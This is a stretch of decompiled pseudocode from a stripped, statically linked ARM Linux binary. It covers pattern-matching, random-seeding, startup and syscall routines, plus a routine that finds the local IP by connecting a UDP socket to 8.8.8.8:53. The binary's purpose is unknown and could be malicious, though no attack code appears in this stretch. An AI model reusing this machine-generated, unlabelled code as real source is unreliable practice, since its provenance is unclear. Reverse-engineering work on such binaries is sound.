              do {
                uVar14 = (uint)*(byte *)((int)&local_828 + (int)pbVar20);
                if ((uVar19 <= uVar14) || (uVar17 = uVar10 + uVar14, uVar16 < uVar17)) {
                  thunk_FUN_0005b784(iVar7);
                  goto LAB_00051fd8;
                }
                FUN_00036ff0(iVar7 + uVar10,pbVar20 + ((uint)&local_828 | 1));
                uVar19 = uVar19 - (uVar14 + 1);
                pbVar20 = pbVar20 + uVar14 + 1;
                uVar10 = uVar17;
              } while (uVar19 != 0);
            }
            *(undefined1 *)(iVar7 + uVar17) = 0;
            iVar21 = FUN_0005d0b8(*param_2,param_2[1] * 4 + 4);
            if (iVar21 != 0) {
              *param_2 = iVar21;
              iVar11 = FUN_00062104(iVar7);
              iVar15 = param_2[1];
              *(int *)(iVar21 + iVar15 * 4) = iVar11;
              if (iVar11 == 0) {
                thunk_FUN_0005b784(iVar7);
                thunk_FUN_0005b784(iVar21);
                *param_2 = 0;
                param_2[1] = 0;
                return 0xffffffff;
              }
              param_2[1] = iVar15 + 1;
              thunk_FUN_0005b784(iVar7);
              goto LAB_00051f70;
            }
            thunk_FUN_0005b784(iVar7);
          }
LAB_00052044:
          if (*param_2 != 0) {
            thunk_FUN_0005b784();
          }
LAB_00051ff4:
          *param_2 = 0;
          param_2[1] = 0;
          return 0xffffffff;
        }
LAB_00051f70:
        uVar12 = uVar12 + 1;
        if (uVar12 == uVar6) {
          uVar8 = 0;
          if (param_2[1] == 0) {
            uVar8 = 0xffffffff;
          }
          return uVar8;
        }
      } while( true );
    }
  }
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_00052090 @ 00052090
// ---------------------------------------------------------

undefined4 FUN_00052090(void)

{
  int iVar1;
  undefined4 local_24;
  undefined2 local_20;
  undefined2 local_1e;
  undefined4 local_1c;
  
  local_24 = 0x10;
  iVar1 = FUN_0005ddb4(2,2,0);
  local_1c = 0;
  if (iVar1 != -1) {
    local_20 = 2;
    local_1c = FUN_0005db08(0x8080808);
    local_1e = FUN_0005db10(0x35);
    FUN_0005da54(iVar1,&local_20);
    FUN_0005da8c(iVar1,&local_20,&local_24);
    FUN_00063784(iVar1);
  }
  return local_1c;
}


// ---------------------------------------------------------
// Function: FUN_0005211c @ 0005211c
// ---------------------------------------------------------

int * FUN_0005211c(undefined4 param_1,undefined4 param_2)

{
  int *piVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  
  piVar1 = (int *)thunk_FUN_0005c234(8);
  if (piVar1 == (int *)0x0) {
    return (int *)0x0;
  }
  *piVar1 = 0;
  piVar1[1] = 0;
  iVar2 = FUN_00062104(param_1);
  if (iVar2 != 0) {
    iVar3 = FUN_00062c48(iVar2,param_2);
    if (iVar3 != 0) {
      iVar7 = 0;
      iVar5 = 4;
      iVar6 = 0;
      do {
        iVar4 = FUN_0005d0b8(iVar6,iVar5);
        if (iVar4 == 0) {
LAB_000521fc:
          *piVar1 = iVar6;
          piVar1[1] = iVar7;
          thunk_FUN_0005b784(iVar2);
          if (iVar7 != 0) {
            iVar2 = 0;
            do {
              if (*(int *)(iVar6 + iVar2 * 4) != 0) {
                thunk_FUN_0005b784();
                *(undefined4 *)(iVar6 + iVar2 * 4) = 0;
              }
              iVar2 = iVar2 + 1;
            } while (iVar7 != iVar2);
            iVar6 = *piVar1;
          }
          if (iVar6 != 0) {
            thunk_FUN_0005b784(iVar6);
          }
          goto LAB_00052250;
        }
        iVar3 = FUN_00062104(iVar3);
        *(int *)(iVar4 + iVar7 * 4) = iVar3;
        iVar6 = iVar4;
        if (iVar3 == 0) goto LAB_000521fc;
        iVar3 = FUN_00062c48(0,param_2);
        iVar5 = iVar5 + 4;
        iVar7 = iVar7 + 1;
      } while (iVar3 != 0);
      *piVar1 = iVar4;
      piVar1[1] = iVar7;
    }
    thunk_FUN_0005b784(iVar2);
    return piVar1;
  }
LAB_00052250:
  thunk_FUN_0005b784(piVar1);
  return (int *)0x0;
}


// ---------------------------------------------------------
// Function: FUN_00052268 @ 00052268
// ---------------------------------------------------------

void FUN_00052268(int *param_1)

{
  int iVar1;
  int iVar2;
  
  if (param_1 == (int *)0x0) {
    return;
  }
  iVar1 = param_1[1];
  if (0 < iVar1) {
    iVar2 = 0;
    do {
      if (*(int *)(*param_1 + iVar2 * 4) != 0) {
        thunk_FUN_0005b784();
        iVar1 = param_1[1];
        *(undefined4 *)(*param_1 + iVar2 * 4) = 0;
      }
      iVar2 = iVar2 + 1;
    } while (iVar2 < iVar1);
  }
  if (*param_1 != 0) {
    thunk_FUN_0005b784();
  }
  thunk_FUN_0005b784(param_1);
  return;
}


// ---------------------------------------------------------
// Function: FUN_000522d4 @ 000522d4
// ---------------------------------------------------------

void FUN_000522d4(void)

{
  longlong lVar1;
  bool bVar2;
  bool bVar3;
  int iVar4;
  uint uVar5;
  int iVar6;
  uint uVar7;
  uint uVar8;
  
  bVar2 = false;
  iVar4 = FUN_0005b27c("/dev/urandom",0);
  if (iVar4 == -1 || iVar4 + 1 < 0 != SCARRY4(iVar4,1)) {
    DAT_000872b0 = FUN_00063918();
    DAT_000872b4 = (int)DAT_000872b0 >> 0x1f;
    uVar5 = FUN_00063720();
    DAT_000872b4 = DAT_000872b4 ^ uVar5;
    uVar5 = FUN_0006306c();
    DAT_000872b4 = DAT_000872b4 ^ (int)uVar5 >> 0x1f;
    DAT_000872b0 = DAT_000872b0 ^ uVar5;
    if (iVar4 != -1) goto LAB_00052364;
    bVar2 = true;
LAB_00052390:
    uVar7 = DAT_000872b4 + 0x9e3779b9 + (uint)(0x80b583ea < DAT_000872b0);
    uVar5 = (DAT_000872b0 + 0x7f4a7c15 >> 0x1e | uVar7 * 4) ^ DAT_000872b0 + 0x7f4a7c15;
    lVar1 = (ulonglong)uVar5 * 0x1ce4e5b9;
    uVar8 = (uint)lVar1;
    uVar5 = (uVar7 ^ uVar7 >> 0x1e) * 0x1ce4e5b9 +
            uVar5 * -0x40a7b893 + (int)((ulonglong)lVar1 >> 0x20);
    uVar8 = (uVar8 >> 0x1b | uVar5 * 0x20) ^ uVar8;
    lVar1 = (ulonglong)uVar8 * 0x133111eb;
    uVar7 = (uint)lVar1;
    uVar5 = (uVar5 ^ uVar5 >> 0x1b) * 0x133111eb +
            uVar8 * -0x6b2fb645 + (int)((ulonglong)lVar1 >> 0x20);
    DAT_000872b4 = uVar5 ^ uVar5 >> 0x1f;
    DAT_000872b0 = (uVar7 >> 0x1f | uVar5 * 2) ^ uVar7;
    bVar3 = true;
    DAT_000872b8 = DAT_000872b0;
    DAT_000872bc = DAT_000872b4;
    if (!bVar2) goto LAB_00052404;
LAB_00052434:
    uVar5 = DAT_000872b4 + 0x9e3779b9 + (uint)(0x80b583ea < DAT_000872b0);
    uVar7 = (DAT_000872b0 + 0x7f4a7c15 >> 0x1e | uVar5 * 4) ^ DAT_000872b0 + 0x7f4a7c15;
    lVar1 = (ulonglong)uVar7 * 0x1ce4e5b9;
    uVar8 = (uint)lVar1;
    uVar5 = (uVar5 ^ uVar5 >> 0x1e) * 0x1ce4e5b9 +
            uVar7 * -0x40a7b893 + (int)((ulonglong)lVar1 >> 0x20);
    uVar8 = (uVar8 >> 0x1b | uVar5 * 0x20) ^ uVar8;
    lVar1 = (ulonglong)uVar8 * 0x133111eb;
    uVar7 = (uint)lVar1;
    uVar5 = (uVar5 ^ uVar5 >> 0x1b) * 0x133111eb +
            uVar8 * -0x6b2fb645 + (int)((ulonglong)lVar1 >> 0x20);
    DAT_000872b4 = uVar5 ^ uVar5 >> 0x1f;
    DAT_000872b0 = (uVar7 >> 0x1f | uVar5 * 2) ^ uVar7;
    bVar2 = true;
    DAT_000872c0 = DAT_000872b0;
    DAT_000872c4 = DAT_000872b4;
    if (!bVar3) goto LAB_000524a0;
LAB_000524c8:
    uVar7 = DAT_000872b4 + 0x9e3779b9 + (uint)(0x80b583ea < DAT_000872b0);
    uVar5 = (DAT_000872b0 + 0x7f4a7c15 >> 0x1e | uVar7 * 4) ^ DAT_000872b0 + 0x7f4a7c15;
    lVar1 = (ulonglong)uVar5 * 0x1ce4e5b9;
    uVar8 = (uint)lVar1;
    uVar5 = (uVar7 ^ uVar7 >> 0x1e) * 0x1ce4e5b9 +
            uVar5 * -0x40a7b893 + (int)((ulonglong)lVar1 >> 0x20);
    uVar8 = (uVar8 >> 0x1b | uVar5 * 0x20) ^ uVar8;
    lVar1 = (ulonglong)uVar8 * 0x133111eb;
    uVar7 = (uint)lVar1;
    uVar5 = (uVar5 ^ uVar5 >> 0x1b) * 0x133111eb +
            uVar8 * -0x6b2fb645 + (int)((ulonglong)lVar1 >> 0x20);
    DAT_000872b4 = uVar5 ^ uVar5 >> 0x1f;
    DAT_000872b0 = (uVar7 >> 0x1f | uVar5 * 2) ^ uVar7;
    DAT_000872c8 = DAT_000872b0;
    DAT_000872cc = DAT_000872b4;
    if (!bVar2) goto LAB_00052530;
  }
  else {
LAB_00052364:
    iVar6 = FUN_000639c4(iVar4,&DAT_000872b0,8);
    if (iVar6 < 1) goto LAB_00052390;
LAB_00052404:
    DAT_000872b8 = DAT_000872b0;
    DAT_000872bc = DAT_000872b4;
    iVar6 = FUN_000639c4(iVar4,&DAT_000872b0,8);
    if (iVar6 < 1) {
      bVar3 = false;
      goto LAB_00052434;
    }
LAB_000524a0:
    DAT_000872c0 = DAT_000872b0;
    DAT_000872c4 = DAT_000872b4;
    iVar6 = FUN_000639c4(iVar4,&DAT_000872b0,8);
    if (iVar6 < 1) {
      bVar2 = false;
      goto LAB_000524c8;
    }
LAB_00052530:
    DAT_000872c8 = DAT_000872b0;
    DAT_000872cc = DAT_000872b4;
    iVar6 = FUN_000639c4(iVar4,&DAT_000872b0,8);
    if (0 < iVar6) goto LAB_000525a8;
  }
  uVar7 = DAT_000872b4 + 0x9e3779b9 + (uint)(0x80b583ea < DAT_000872b0);
  uVar5 = (DAT_000872b0 + 0x7f4a7c15 >> 0x1e | uVar7 * 4) ^ DAT_000872b0 + 0x7f4a7c15;
  lVar1 = (ulonglong)uVar5 * 0x1ce4e5b9;
  uVar8 = (uint)lVar1;
  uVar5 = (uVar7 ^ uVar7 >> 0x1e) * 0x1ce4e5b9 +
          uVar5 * -0x40a7b893 + (int)((ulonglong)lVar1 >> 0x20);
  uVar8 = (uVar8 >> 0x1b | uVar5 * 0x20) ^ uVar8;
  lVar1 = (ulonglong)uVar8 * 0x133111eb;
  uVar7 = (uint)lVar1;
  uVar5 = (uVar5 ^ uVar5 >> 0x1b) * 0x133111eb +
          uVar8 * -0x6b2fb645 + (int)((ulonglong)lVar1 >> 0x20);
  DAT_000872b4 = uVar5 ^ uVar5 >> 0x1f;
  DAT_000872b0 = (uVar7 >> 0x1f | uVar5 * 2) ^ uVar7;
LAB_000525a8:
  DAT_000872d0 = DAT_000872b0;
  DAT_000872d4 = DAT_000872b4;
  FUN_00063784(iVar4);
  return;
}


// ---------------------------------------------------------
// Function: FUN_0005a424 @ 0005a424
// ---------------------------------------------------------

bool FUN_0005a424(uint *param_1,int param_2,int *param_3)

{
  uint *puVar1;
  uint uVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  byte *pbVar6;
  uint *puVar7;
  byte *pbVar8;
  int iVar9;
  uint uVar10;
  uint unaff_r10;
  uint uVar11;
  bool bVar12;
  
  iVar9 = *param_3;
  iVar5 = 0;
  uVar2 = (uint)(byte)*param_1;
  puVar7 = param_1;
  do {
    if (uVar2 != 0) {
      unaff_r10 = (uint)(byte)param_1[iVar5 * 2 + 2];
    }
    if (uVar2 == 0 || unaff_r10 == 4) {
      uVar2 = *puVar7;
      if ((uVar2 & 0xff) == 0) {
        return true;
      }
      uVar10 = puVar7[1];
      iVar9 = FUN_0005a424(puVar7 + 4,param_2 + iVar5,param_3);
      if (iVar9 != 0) {
        return true;
      }
      if (*(char *)(param_2 + iVar5) == '\0') {
        return false;
      }
      iVar9 = FUN_0005a6c8(uVar2,uVar10);
      if (iVar9 == 0) {
        return false;
      }
      iVar5 = FUN_0005a424(puVar7 + 4,param_2 + iVar5 + 1,param_3);
      if (iVar5 != 0) {
        *param_3 = *param_3 + 1;
        return true;
      }
      return false;
    }
    iVar4 = iVar9 + iVar5;
    pbVar8 = (byte *)(param_2 + iVar5);
    if (unaff_r10 == 5) {
      uVar2 = (uint)*pbVar8;
      pbVar6 = pbVar8;
      if (uVar2 == 0) goto LAB_0005a670;
      uVar11 = *puVar7;
      iVar9 = 0;
      uVar10 = puVar7[1];
      do {
        uVar2 = FUN_0005a6c8(uVar11,uVar10,uVar2 & 0xff);
        bVar12 = uVar2 != 0;
        if (bVar12) {
          *param_3 = iVar4 + iVar9 + 1;
          iVar3 = param_2 + iVar9;
          iVar9 = iVar9 + 1;
          uVar2 = (uint)*(byte *)(iVar3 + iVar5 + 1);
        }
      } while (bVar12 && uVar2 != 0);
      pbVar6 = (byte *)(param_2 + iVar5 + iVar9);
      if (pbVar8 <= pbVar6) {
LAB_0005a670:
        do {
          iVar5 = FUN_0005a424(puVar7 + 4,pbVar6,param_3);
          if (iVar5 != 0) {
            return true;
          }
          pbVar6 = pbVar6 + -1;
          *param_3 = *param_3 + -1;
        } while (pbVar8 <= pbVar6);
      }
      *param_3 = iVar4;
      return false;
    }
    if (unaff_r10 == 6) {
      uVar2 = (uint)*pbVar8;
      if (uVar2 == 0) {
        return false;
      }
      uVar11 = *puVar7;
      uVar10 = puVar7[1];
      iVar9 = 0;
      do {
        uVar2 = FUN_0005a6c8(uVar11,uVar10,uVar2 & 0xff);
        bVar12 = uVar2 != 0;
        if (bVar12) {
          *param_3 = iVar4 + iVar9 + 1;
          iVar3 = param_2 + iVar9;
          iVar9 = iVar9 + 1;
          uVar2 = (uint)*(byte *)(iVar3 + iVar5 + 1);
        }
      } while (bVar12 && uVar2 != 0);
      pbVar6 = (byte *)(param_2 + iVar5 + iVar9);
      if (pbVar8 < pbVar6) {
        do {
          iVar5 = FUN_0005a424(puVar7 + 4,pbVar6,param_3);
          if (iVar5 != 0) {
            return true;
          }
          pbVar6 = pbVar6 + -1;
          *param_3 = *param_3 + -1;
        } while (pbVar8 < pbVar6);
        return false;
      }
      return false;
    }
    if (uVar2 == 3 && unaff_r10 == 0) {
      return *pbVar8 == 0;
    }
    *param_3 = iVar4 + 1;
    if (*pbVar8 == 0) break;
    uVar2 = *puVar7;
    puVar1 = puVar7 + 1;
    puVar7 = puVar7 + 2;
    iVar4 = FUN_0005a6c8(uVar2,*puVar1);
    iVar5 = iVar5 + 1;
    uVar2 = unaff_r10;
  } while (iVar4 != 0);
  *param_3 = iVar9;
  return false;
}


// ---------------------------------------------------------
// Function: FUN_0005a6c8 @ 0005a6c8
// ---------------------------------------------------------

uint FUN_0005a6c8(uint param_1,uint param_2,uint param_3)

{
  uint uVar1;
  
  if ((param_1 & 0xff) - 1 < 0xf) {
    uVar1 = param_1 & 0xff;
    switch(param_1 & 0xff) {
    case 1:
      break;
    default:
      goto switchD_0005a6e0_caseD_2;
    case 8:
      uVar1 = FUN_0005a804(param_3);
      return uVar1;
    case 9:
      uVar1 = FUN_0005a804(param_3);
      return uVar1 ^ 1;
    case 10:
switchD_0005a6e0_caseD_a:
      return (uint)(param_3 - 0x30 < 10);
    case 0xb:
      return (uint)(param_3 - 0x3a < 0xfffffff6);
    case 0xc:
      uVar1 = 1;
      if ((param_3 != 0x5f) && ((param_3 | 0x20) - 0x7b < 0xffffffe6))
      goto switchD_0005a6e0_caseD_a;
      break;
    case 0xd:
      uVar1 = 0;
      if (param_3 != 0x5f) {
        if (0xffffffe5 < (param_3 | 0x20) - 0x7b) {
          return 0;
        }
        return (uint)(param_3 - 0x3a < 0xfffffff6);
      }
      break;
    case 0xe:
      return (uint)(param_3 == 0x20 || param_3 - 9 < 5);
    case 0xf:
      uVar1 = param_3 - 0x20;
      if (uVar1 != 0) {
        uVar1 = 1;
      }
      return uVar1 & param_3 - 0xe < 0xfffffffb;
    }
  }
  else {
switchD_0005a6e0_caseD_2:
    uVar1 = (uint)((param_2 & 0xff) == param_3);
  }
  return uVar1;
}


// ---------------------------------------------------------
// Function: FUN_0005a804 @ 0005a804
// ---------------------------------------------------------

bool FUN_0005a804(uint param_1,byte *param_2)

{
  bool bVar1;
  uint uVar2;
  uint uVar3;
  bool bVar4;
  bool bVar5;
  
  uVar2 = param_1 - 0x20;
  if (uVar2 != 0) {
    uVar2 = 1;
  }
  bVar4 = param_1 - 0x30 < 10;
  bVar5 = (param_1 | 0x20) - 0x61 < 0x1a;
  do {
    uVar3 = (uint)*param_2;
    if (param_1 != 0x2d) {
      if (uVar3 != 0 && uVar3 != 0x2d) {
        if ((((param_2[1] == 0x2d) && (param_1 <= param_2[2])) && (uVar3 <= param_1)) &&
           (param_2[2] != 0)) {
          return true;
        }
        goto LAB_0005a8ac;
      }
      if (uVar3 == param_1) {
        return true;
      }
      goto switchD_0005aa58_caseD_44;
    }
LAB_0005a8ac:
    if (uVar3 != 0x5c) {
      if (uVar3 == param_1) {
        if (param_1 != 0x2d) {
          return true;
        }
        if (param_2[-1] == 0) {
          return true;
        }
        return param_2[1] == 0;
      }
      goto switchD_0005aa58_caseD_44;
    }
    param_2 = param_2 + 1;
    uVar3 = (uint)*param_2;
    bVar1 = bVar4;
    switch(uVar3) {
    case 0x44:
      if (param_1 - 0x3a < 0xfffffff6) {
        return true;
      }
      break;
    default:
      if (uVar3 == param_1) {
        return true;
      }
      break;
    case 0x53:
      if ((uVar2 & param_1 - 0xe < 0xfffffffb) != 0) {
        return true;
      }
      break;
    case 0x57:
      bVar1 = param_1 - 0x3a < 0xfffffff6;
      if (param_1 != 0x5f && !bVar5) goto switchD_0005a8cc_caseD_64;
      break;
    case 0x73:
      if (param_1 == 0x20 || param_1 - 9 < 5) {
        return true;
      }
      break;
    case 0x77:
      if (param_1 == 0x5f || bVar5) {
        return true;
      }
    case 100:
switchD_0005a8cc_caseD_64:
      if (bVar1) {
        return true;
      }
    }
    if (uVar3 == param_1) {
      bVar1 = true;
      uVar3 = param_1;
      switch(param_1) {
      case 0x44:
      case 0x53:
      case 0x57:
      case 100:
      case 0x73:
      case 0x77:
        break;
      default:
        goto switchD_0005aa58_caseD_45;
      }
    }
switchD_0005aa58_caseD_44:
    param_2 = param_2 + 1;
    if (uVar3 == 0) {
      bVar1 = false;
switchD_0005aa58_caseD_45:
      return bVar1;
    }
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_0005ab68 @ 0005ab68
// ---------------------------------------------------------

int FUN_0005ab68(void)

{
  int iVar1;
  int iVar2;
  byte bVar3;
  byte local_90 [128];
  
  FUN_00061b28(local_90 + 1,0,0x7f);
  local_90[0] = 1;
  software_interrupt(0);
  iVar2 = 0;
  iVar1 = 0;
  do {
    bVar3 = local_90[iVar2];
    if (bVar3 != 0) {
      do {
        iVar1 = iVar1 + 1;
        bVar3 = bVar3 - 1 & bVar3;
      } while (bVar3 != 0);
      local_90[iVar2] = 0;
    }
    iVar2 = iVar2 + 1;
  } while (iVar2 != 0x80);
  return iVar1;
}


// ---------------------------------------------------------
// Function: FUN_0005abe4 @ 0005abe4
// ---------------------------------------------------------

void FUN_0005abe4(int param_1)

{
  int iVar1;
  uint uVar2;
  
  software_interrupt(0);
  uVar2 = *(uint *)(param_1 + 8) + 4;
  if (uVar2 != 0) {
    uVar2 = *(uint *)(param_1 + 8);
  }
  if (0xfffff000 < uVar2) {
    iVar1 = -uVar2;
    uVar2 = coproc_movefrom_User_R_Thread_and_Process_ID();
    *(int *)(uVar2 - 0x5c) = iVar1;
  }
  FUN_0005b784(param_1,uVar2,0,0);
  return;
}


// ---------------------------------------------------------
// Function: FUN_0005ac38 @ 0005ac38
// ---------------------------------------------------------

int FUN_0005ac38(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  
  iVar1 = FUN_0005b27c(param_1,&DAT_00084000);
  iVar3 = 0;
  if (-1 < iVar1) {
    iVar2 = FUN_0005b388(1,0x818);
    if (iVar2 == 0) {
      software_interrupt(0);
    }
    else {
      *(int *)(iVar2 + 8) = iVar1;
      iVar3 = iVar2;
    }
  }
  return iVar3;
}


// ---------------------------------------------------------
// Function: FUN_0005ac88 @ 0005ac88
// ---------------------------------------------------------

int FUN_0005ac88(undefined4 *param_1)

{
  int iVar1;
  int iVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  
  iVar1 = param_1[3];
  if ((int)param_1[4] <= iVar1) {
    iVar2 = param_1[2];
    software_interrupt(0);
    if (iVar2 < 1) {
      if (iVar2 == -2 || iVar2 == 0) {
        return 0;
      }
      iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
      *(int *)(iVar1 + -0x5c) = -iVar2;
      return 0;
    }
    iVar1 = 0;
    param_1[4] = iVar2;
  }
  uVar3 = *(undefined4 *)((int)param_1 + iVar1 + 0x20);
  param_1[3] = iVar1 + (uint)*(ushort *)((int)param_1 + iVar1 + 0x28);
  uVar4 = *(undefined4 *)((int)param_1 + iVar1 + 0x24);
  *param_1 = uVar3;
  param_1[1] = uVar4;
  return (int)param_1 + iVar1 + 0x18;
}


// ---------------------------------------------------------
// Function: FUN_0005ad08 @ 0005ad08
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0005ae54) */
/* WARNING: Removing unreachable block (ram,0x0005b108) */

void FUN_0005ad08(int param_1,char *param_2)

{
  code *pcVar1;
  char cVar2;
  undefined4 *puVar3;
  char *pcVar4;
  int iVar6;
  uint uVar7;
  int iVar8;
  uint uVar9;
  undefined4 uVar10;
  int *piVar11;
  int *piVar12;
  int iVar13;
  uint *puVar14;
  bool bVar15;
  undefined8 local_d8;
  undefined8 uStack_d0;
  undefined8 local_c8;
  int *apiStack_c0 [4];
  int local_b0;
  int local_ac;
  undefined4 local_a8;
  int local_94;
  int local_90;
  int local_8c;
  int local_88;
  int local_64;
  int local_5c;
  char *local_44;
  int local_40;
  char *pcVar5;
  
  FUN_00061b28(apiStack_c0,0,0x98);
  puVar3 = (undefined4 *)(param_1 + 4);
  iVar8 = -1;
  do {
    piVar11 = puVar3 + -1;
    iVar8 = iVar8 + 1;
    puVar3 = puVar3 + 1;
  } while (*piVar11 != 0);
  DAT_000873b0 = (uint *)(param_1 + iVar8 * 4 + 4);
  uVar9 = *DAT_000873b0;
  if (uVar9 != 0) {
    do {
      if (uVar9 < 0x26) {
        apiStack_c0[uVar9] = (int *)*puVar3;
      }
      uVar9 = puVar3[1];
      puVar3 = puVar3 + 2;
    } while (uVar9 != 0);
    if (local_40 != 0) {
      DAT_00087268 = local_40;
    }
  }
  DAT_000873c4 = local_a8;
  if (param_2 != (char *)0x0) {
    local_44 = param_2;
  }
  DAT_00087270 = "";
  pcVar5 = DAT_00087270;
  pcVar4 = DAT_00087270;
  if (local_44 != (char *)0x0) {
    pcVar5 = local_44;
    pcVar4 = local_44;
    DAT_00087270 = local_44;
  }
  do {
    do {
      DAT_0008726c = pcVar4;
      pcVar4 = pcVar5 + 1;
      cVar2 = *pcVar5;
      pcVar5 = pcVar4;
    } while (cVar2 == '/');
    pcVar4 = DAT_0008726c;
  } while (cVar2 != '\0');
  if (local_ac != 0) {
    iVar8 = 0;
    piVar12 = (int *)0x0;
    piVar11 = apiStack_c0[3];
    uVar9 = DAT_00083bf8;
    do {
      iVar6 = *piVar11;
      if (iVar6 == 6) {
        iVar8 = (int)apiStack_c0[3] - piVar11[2];
      }
      else {
        if (iVar6 == 7) {
          piVar12 = piVar11;
        }
        if (((iVar6 == 0x6474e551) && (uVar7 = piVar11[5], uVar9 < uVar7)) &&
           (uVar9 = uVar7, DAT_00083bf8 = uVar7, 0x7fffff < uVar7)) {
          uVar9 = 0x800000;
          DAT_00083bf8 = uVar9;
        }
      }
      piVar11 = (int *)((int)piVar11 + local_b0);
      local_ac = local_ac + -1;
    } while (local_ac != 0);
    if (piVar12 != (int *)0x0) {
      DAT_00087308 = piVar12[7];
      DAT_00087300 = piVar12[4];
      DAT_000872fc = piVar12[2] + iVar8;
      DAT_000873c0 = 1;
      DAT_00087304 = piVar12[5];
      DAT_000873b4 = (undefined4 *)&DAT_000872f8;
    }
  }
  uVar9 = DAT_000872fc - 8U & DAT_00087308 - 1;
  DAT_00087304 = (DAT_00087308 - 1 & -(DAT_00087304 + DAT_000872fc)) + DAT_00087304;
  DAT_000873bc = DAT_00087308;
  if (DAT_00087308 < 4) {
    DAT_000873bc = 4;
  }
  if (DAT_00087308 < 4) {
    DAT_00087308 = DAT_000873bc;
  }
  DAT_000873b8 = uVar9 + DAT_00087304 + DAT_000873bc + 0x83 & 0xfffffffc;
  DAT_0008730c = uVar9 + 8;
  if (DAT_000873b8 < 0xb5) {
    iVar8 = 0x86f70;
  }
  else {
    iVar8 = 0;
    software_interrupt(0);
  }
  puVar14 = (uint *)(iVar8 + DAT_000873b8 + ~DAT_000873c0 * 4);
  iVar13 = iVar8 + (DAT_000873bc - 1 & -iVar8 - 0x70U);
  iVar6 = iVar13 + 0x70;
  DAT_0008728c = param_1;
  if (DAT_000873b4 != (undefined4 *)0x0) {
    piVar11 = (int *)(iVar8 + DAT_000873b8 + DAT_000873c0 * -4);
    puVar3 = DAT_000873b4;
    do {
      uVar10 = puVar3[1];
      *piVar11 = iVar6 + puVar3[5];
      FUN_00036ff0(iVar6 + puVar3[5],uVar10,puVar3[2]);
      puVar3 = (undefined4 *)*puVar3;
      piVar11 = piVar11 + 1;
    } while (puVar3 != (undefined4 *)0x0);
  }
  uVar9 = DAT_000873c0;
  *(uint **)(iVar13 + 0x6c) = puVar14;
  *puVar14 = uVar9;
  *(int *)iVar13 = iVar13;
  software_interrupt(0);
  if (-1 < iVar6) {
    if (iVar6 == 0) {
      DAT_000873a8 = 1;
    }
    *(undefined4 *)(iVar13 + 0x18) = 2;
    software_interrupt(0);
    *(undefined4 **)(iVar13 + 0x10) = &DAT_00087278;
    *(undefined **)(iVar13 + 0x58) = &DAT_000873c8;
    iVar8 = DAT_00087268;
    *(int *)(iVar13 + 0x44) = iVar13 + 0x44;
    *(int *)(iVar13 + 0xc) = iVar8;
    *(int *)(iVar13 + 8) = iVar13;
    *(int *)(iVar13 + 4) = iVar13;
    if (local_5c == 0) {
      DAT_00087290 = 0xc1e0a750;
    }
    else {
      FUN_00036ff0(&DAT_00087290,local_5c,4);
    }
    iVar8 = coproc_movefrom_User_R_Thread_and_Process_ID();
    *(undefined4 *)(iVar8 + -8) = DAT_00087290;
    if (local_94 == local_90) {
      bVar15 = local_8c == local_88;
      if (bVar15) {
        local_8c = local_64;
      }
      if (bVar15 && local_8c == 0) {
        return;
      }
    }
    local_d8 = DAT_000261b0;
    uStack_d0 = DAT_000261b8;
    local_c8 = DAT_000261c0;
    software_interrupt(0);
    if (&stack0x00000000 != (undefined1 *)0xd7 &&
        (int)&local_d8 + 1 < 0 == SCARRY4((int)&local_d8,1)) {
      iVar8 = -6;
      do {
        if ((*(ushort *)((int)&local_d8 - iVar8) & 0x20) != 0) {
          software_interrupt(0);
        }
        iVar8 = iVar8 + -8;
      } while (iVar8 != -0x1e);
      DAT_000873aa = 1;
      return;
    }
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5b0d0);
    (*pcVar1)();
  }
                    /* WARNING: Does not return */
  pcVar1 = (code *)software_udf(0,0x5b030);
  (*pcVar1)();
}


// ---------------------------------------------------------
// Function: FUN_0005b128 @ 0005b128
// ---------------------------------------------------------

void FUN_0005b128(code *param_1,int param_2,undefined4 *param_3)

{
  FUN_0005ad08(param_3 + param_2 + 1,*param_3);
  FUN_0005b194();
  (*param_1)(param_2,param_3,param_3 + param_2 + 1);
  FUN_0005b1f4();
  FUN_00060e90();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_0005b194 @ 0005b194
// ---------------------------------------------------------

void FUN_0005b194(void)

{
  code *pcVar1;
  
  FUN_00063b1c();
  for (pcVar1 = entry; pcVar1 < entry; pcVar1 = pcVar1 + 4) {
    (**(code **)pcVar1)();
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_0005b1c0 @ 0005b1c0
// ---------------------------------------------------------

int FUN_0005b1c0(void)

{
  int iVar1;
  
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  return iVar1 + -0x5c;
}


// ---------------------------------------------------------
// Function: FUN_0005b1f4 @ 0005b1f4
// ---------------------------------------------------------

undefined4 FUN_0005b1f4(undefined4 param_1)

{
  code *pcVar1;
  
  pcVar1 = entry;
  while (entry < pcVar1) {
    pcVar1 = pcVar1 + -4;
    param_1 = (**(code **)pcVar1)();
  }
  return param_1;
}


// ---------------------------------------------------------
// Function: FUN_0005b224 @ 0005b224
// ---------------------------------------------------------

uint FUN_0005b224(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (0xfffff000 < param_1) {
    iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
    *(uint *)(iVar1 + -0x5c) = -param_1;
    param_1 = 0xffffffff;
  }
  return param_1;
}


// ---------------------------------------------------------
// Function: FUN_0005b27c @ 0005b27c
// ---------------------------------------------------------

undefined8 FUN_0005b27c(uint param_1,uint param_2)

{
  int iVar1;
  uint uVar2;
  
  uVar2 = param_2 | 0x20000;
  software_interrupt(0);
  if (((param_2 & 0x80000) == 0) || ((int)param_1 < 0)) {
    if (0xfffff000 < param_1) {
      iVar1 = -param_1;
      param_1 = 0xffffffff;
      uVar2 = coproc_movefrom_User_R_Thread_and_Process_ID();
      *(int *)(uVar2 - 0x5c) = iVar1;
    }
  }
  else {
    uVar2 = 2;
    software_interrupt(0);
  }
  return CONCAT44(uVar2,param_1);
}


// ---------------------------------------------------------
// Function: FUN_0005b310 @ 0005b310
